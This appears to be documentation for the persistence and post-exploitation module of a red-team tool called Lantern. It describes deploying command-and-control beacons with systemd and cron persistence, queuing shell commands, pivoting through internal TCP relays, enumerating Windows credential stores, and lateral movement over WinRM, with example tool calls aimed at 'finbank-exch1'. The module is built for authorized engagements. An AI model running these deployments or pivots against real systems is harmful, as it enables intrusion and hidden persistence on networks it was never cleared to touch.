# Persistence

Post-exploitation in Lantern is a **beacon**: an authorized-deployment
collection agent that checks in to your Lantern collector with host
inventory, receives queued commands, and can relay traffic into the target's
internal network. Everything about it is built for a written, auditable
engagement: quiet by default, self-identifying, removable with one command.

> `beacon_deploy` performs an active deployment — it requires the
> operator's written engagement reference **and** `--offensive`. The
> read-only companions (`beacon_ingest`, `beacon_status`, `beacon_jobs`)
> do not demand the flag; only deployment is an attack action.

## The pieces

| Tool | Role | Gate |
|---|---|---|
| `beacon_deploy` | generate and stage a Linux beacon for an in-scope endpoint | `authorization` + `--offensive` |
| `win_beacon_deploy` | the same for a Windows endpoint (PowerShell agent) | `authorization` + `--offensive` |
| `beacon_ingest` | parse one check-in body into the campaign record | read-only |
| `beacon_status` | the live fleet view: hosts, check-in age, snapshot fields | read-only |
| `beacon_jobs` | the command channel: queue jobs, review results | operator-run |
| `beacon_pivot` | internal recon and TCP relay through a beacon host | operator-run |
| `win_beacon_cred_surface` | summarize a Windows inventory's credential surface (presence only) | read-only |

## `beacon_deploy`

```json
{
  "tool": "beacon_deploy",
  "input": {
    "authorization": "ERO-2026-118, operator approval in-session",
    "collector_url": "http://collector.lantern.local:7800",
    "host_label": "finbank-exch1",
    "interval_min": 15
  }
}
```

What it returns is a **self-contained POSIX script**. It records host
inventory — identity, network peers, listening ports, active users,
persistence state, resource state — and posts it to your collector's
`/ingest` endpoint with an auth token.

| Parameter | Default | Meaning |
|---|---|---|
| `authorization` | required | engagement reference, stored on every artifact |
| `collector_url` | required | this Lantern's collector, e.g. `http://collector.lantern.local:7800` |
| `token` | generated | shared auth token, `lntn-`-prefixed |
| `interval_min` | `15` | check-in interval — **keep it high: quiet by design** |
| `host_label` | none | your operator label for the endpoint |

The token is generated when omitted and shown once; every check-in carries
it in the `X-LNTN-Auth` header, with the host id in `X-LNTN-Host`.

### The compiled beacon

For deployed use, build the dedicated binary:

```sh
cargo build -p lantern-beacon --release
```

`target/release/lantern-beacon` is a small, standalone binary (a few hundred
KB, no dependencies beyond libc) with four modes:

```sh
lantern-beacon version      # version line
lantern-beacon loop         # one check-in cycle
lantern-beacon --loop       # check in forever, sleeping LNTN_INTERVAL between cycles
lantern-beacon install      # persistence via systemd-user + cron fallback
lantern-beacon uninstall    # service disabled, unit and binary removed
```

It is configured entirely by environment:

| Variable | Meaning |
|---|---|
| `LNTN_COLLECTOR` | collector URL, e.g. `http://collector.lantern.local:7800` |
| `LNTN_TOKEN` | the shared auth token |
| `LNTN_INTERVAL` | check-in interval in seconds, default `900` |

The beacon identifies itself in its systemd service description, spools
results locally between check-ins (so a failed check-in never loses data),
and uninstall mode removes the unit and itself. It reports honestly: agent
version, hostname, user, kernel, architecture, uptime.

## The collector

The collector is not a separate service you install — it is built into
`lantern daemon`. Start the daemon and it opens the beacon endpoint:

```sh
lantern daemon
```

```
lantern daemon: polling /home/ianclemence/.local/share/lantern/lantern.db every 30s
lantern collector: beacon endpoint on http://0.0.0.0:7800/ingest
```

| Variable | Meaning |
|---|---|
| `LANTERN_C2_PORT` | fixed collector port; default is an ephemeral free port |
| `LANTERN_C2_TOKEN` | when set, check-ins must carry this exact token (strict mode) |

The collector validates its boundary before anything is stored: host_id
charset plus a traversal check, the `lntn-` auth format, an optional strict
shared token, a file cap, and a loud bind failure — if the port is taken,
it tells you beacons will fail rather than failing silently. Check-ins are
parsed by the same code as `beacon_ingest` and filed as host records in
SQLite (`beacon_checkins`, persistent since schema v9 — a crash or a second
Lantern instance cannot lose or fork the record).

## The command channel

`beacon_jobs` is the operator's channel to deployed hosts. **Queue** a
shell command for a beacon host; it executes on the beacon's next check-in
(60-second timeout, 8 KB output cap, charset-validated at both ends), and
the result comes back on the check-in after that. **List** reviews the
pipeline: pending jobs, sent jobs, and reported results.

```json
{"tool": "beacon_jobs", "input": {"action": "queue", "host": "finbank-exch1", "command": "id; ss -tlnp"}}
{"tool": "beacon_jobs", "input": {"action": "list"}}
```

Job ids are hex-validated, commands are capped at 256 characters, and at
most ten jobs run per check-in. The wire contract is plain text by design —
`job:<hexid>:<command>` out, `result:<hexid>:<output>` back — so you can
debug it with nothing but netcat.

## Internal recon and TCP relay

`beacon_pivot` turns a compromised (engagement-authorized) beacon host into
your path into the internal segment.

**Internal recon** queues an internal-scan job the beacon executes from its
own vantage:

```json
{"tool": "beacon_pivot", "input": {"action": "internal-scan", "host": "finbank-exch1", "cidr": "10.20.0.0/24"}}
```

**TCP relay** opens a listener on the beacon's loopback that forwards every
byte to one internal service — point client tools at that loopback port
*from the beacon host* to reach an internal web UI, SMB, RDP, or MSSQL:

```json
{"tool": "beacon_pivot", "input": {"action": "relay", "host": "finbank-exch1", "target_host": "10.20.0.15", "target_port": 3389, "listen_port": 13389}}
```

v1 relays exactly one service per job and holds no session state; a full
SOCKS proxy over the beacon is the planned next step. The relay validates
its ports (1–65535, numeric) at both ends.

## The Windows beacon

`win_beacon_deploy` stages the Windows equivalent: a self-contained
PowerShell script that records identity, OS build, domain role, AV product,
local-admin group members, network adapters, listening ports, established
peers, running services, scheduled-task names, recent 4624 logons, and
**credential-store presence** — cmdkey entry count, DPAPI blob count,
browser Login Data files.

`win_beacon_cred_surface` then reads one inventory payload and summarizes
the credential surface: which stores exist, domain role, local admin
exposure, wifi profile count, logon cadence.

Presence only, deliberately: the analyzer **counts and classifies, it never
emits credential material**. What you do about an exposed DPAPI store is an
operator decision with its own authorization, not a default pipeline step.

## Lateral movement, in one hop

When the internal picture is built, `ad_graph` computes BFS shortest attack
paths over LDAP (users, groups, computers, trusts; Kerberoastable and
AS-REP-roastable accounts flagged), and `lateral_exec` executes **one
command** on one internal host using a credential already discovered in the
flow — the last hop of an `ad_graph` chain. Transports are WinRM over 5985/
5986 with a full in-process NTLMv2 handshake, or SSH.

One command, one host, one credential from the graph, fully audited. That
is the intended shape of lateral work in Lantern: a deliberate operator
step, not an autonomous sweep.

## teardown

End every engagement by removing what you deployed:

```sh
lantern-beacon uninstall      # on the target: disables the service, removes unit + binary
```

and confirm the collector's fleet view is clean:

```json
{"tool": "beacon_status", "input": {}}
```
